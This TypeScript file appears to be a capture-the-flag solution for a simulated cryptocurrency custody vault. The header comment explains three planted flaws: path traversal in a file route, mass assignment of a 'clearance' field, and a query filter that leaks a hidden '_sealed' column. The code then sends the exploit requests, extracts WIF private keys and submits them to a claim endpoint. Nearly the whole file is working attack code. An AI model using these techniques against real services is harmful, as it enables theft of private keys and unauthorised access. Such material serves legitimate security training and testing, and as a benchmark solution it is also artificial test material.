// superbot-heist-warmup-01 :: Tendrelo Custody vault, tiers 1 to 3.
//
// The vault has one planted weakness behind each of the three tiers it holds. Read off
// program/env/server.mjs, they are:
//
//   tier 1  GET /v1/files only checks that the name begins with "public/", then resolves the
//           segments against /srv/vault, so a name that starts there and walks up reaches the
//           key tree: public/../keys/tier-01.wif.
//   tier 2  POST /v1/account copies every field of the body into the profile, so an extra
//           "clearance" rides along and the custody route then hands over the tier 2 WIF.
//   tier 3  POST /v1/query validates only the first column after "show"; the hidden _sealed
//           column of the treasury desk comes back unchecked beside a visible one.
//
// Nothing here reads the clock or draws random numbers, so a replay sends the same requests and
// leaves the same state. Every target and body is the shortest that works: wire bytes break ties
// between equal scores, so claims present the key as a WIF (52 characters) rather than as 64 hex
// characters, the profile name is one character, and the query filters on plan="custody" (7
// characters) instead of the desk's name. Reading the brief is the only file this touches.
import { readFileSync } from "node:fs";
import { Agent, request } from "node:http";

const origin = process.env.MAKEFUN_ENV_URL ?? "";
if (origin === "") throw new Error("MAKEFUN_ENV_URL is unset");

const briefFile = process.env.MAKEFUN_PROMPT_FILE ?? "";
if (briefFile !== "") readFileSync(briefFile, "utf8");

const vault = new URL(origin);
const port = vault.port === "" ? "80" : vault.port;
const transport = new Agent({ keepAlive: true, maxSockets: 1 });

interface Answer {
  status: number;
  data: any;
}

function send(method: string, path: string, body?: string): Promise<Answer> {
  return new Promise((resolve, reject) => {
    const headers: Record<string, string | number> = {};
    if (body !== undefined) {
      headers["content-type"] = "application/json";
      headers["content-length"] = Buffer.byteLength(body);
    }
    const req = request(
      { host: vault.hostname, port, method, path, agent: transport, headers },
      (res) => {
        const parts: Buffer[] = [];
        res.on("data", (part: Buffer) => parts.push(part));
        res.on("end", () => {
          const text = Buffer.concat(parts).toString("utf8");
          let data: any = null;
          try {
            data = JSON.parse(text);
          } catch {
            data = null;
          }
          resolve({ status: res.statusCode ?? 0, data });
        });
        res.on("error", reject);
      },
    );
    req.on("error", reject);
    req.end(body);
  });
}

function text(value: unknown): string {
  return typeof value === "string" ? value.trim() : "";
}

async function takeTier1(): Promise<string> {
  const answer = await send("GET", "/v1/files?name=public/../keys/tier-01.wif");
  if (answer.status !== 200) {
    console.log("tier 1: the file route answered " + String(answer.status));
    return "";
  }
  return text(answer.data?.text);
}

async function takeTier2(): Promise<string> {
  const written = await send(
    "POST",
    "/v1/account",
    '{"display_name":"a","clearance":"custodian"}',
  );
  if (written.status !== 200) {
    console.log("tier 2: the profile route answered " + String(written.status));
    return "";
  }
  const answer = await send("GET", "/v1/custody/sealed");
  if (answer.status !== 200) {
    console.log("tier 2: the custody route answered " + String(answer.status));
    return "";
  }
  return text(answer.data?.sealed?.wif);
}

async function takeTier3(): Promise<string> {
  const answer = await send(
    "POST",
    "/v1/query",
    '{"q":"find accounts where plan=\\"custody\\"show name,_sealed"}',
  );
  if (answer.status !== 200) {
    console.log("tier 3: the query route answered " + String(answer.status));
    return "";
  }
  const rows: any[] = Array.isArray(answer.data?.rows) ? answer.data.rows : [];
  for (const row of rows) {
    const sealed = row?._sealed;
    if (typeof sealed === "string" && sealed !== "") return sealed;
  }
  return "";
}

const won: number[] = [];

async function claim(tier: number, key: string): Promise<void> {
  if (key === "") {
    console.log("tier " + String(tier) + ": no key came back, so nothing to claim");
    return;
  }
  const body = '{"tier":' + String(tier) + ',"key":"' + key + '"}';
  const answer = await send("POST", "/v1/claim", body);
  if (answer.status === 200 && answer.data?.correct === true) {
    won.push(tier);
    console.log("tier " + String(tier) + ": claimed" + (answer.data?.first === true ? " first" : ""));
    return;
  }
  console.log("tier " + String(tier) + ": refused, " + String(answer.status));
}

await claim(1, await takeTier1());
await claim(2, await takeTier2());
await claim(3, await takeTier3());

transport.destroy();
console.log("took " + String(won.length) + "/3" + (won.length > 0 ? " (tiers " + won.join(",") + ")" : ""));
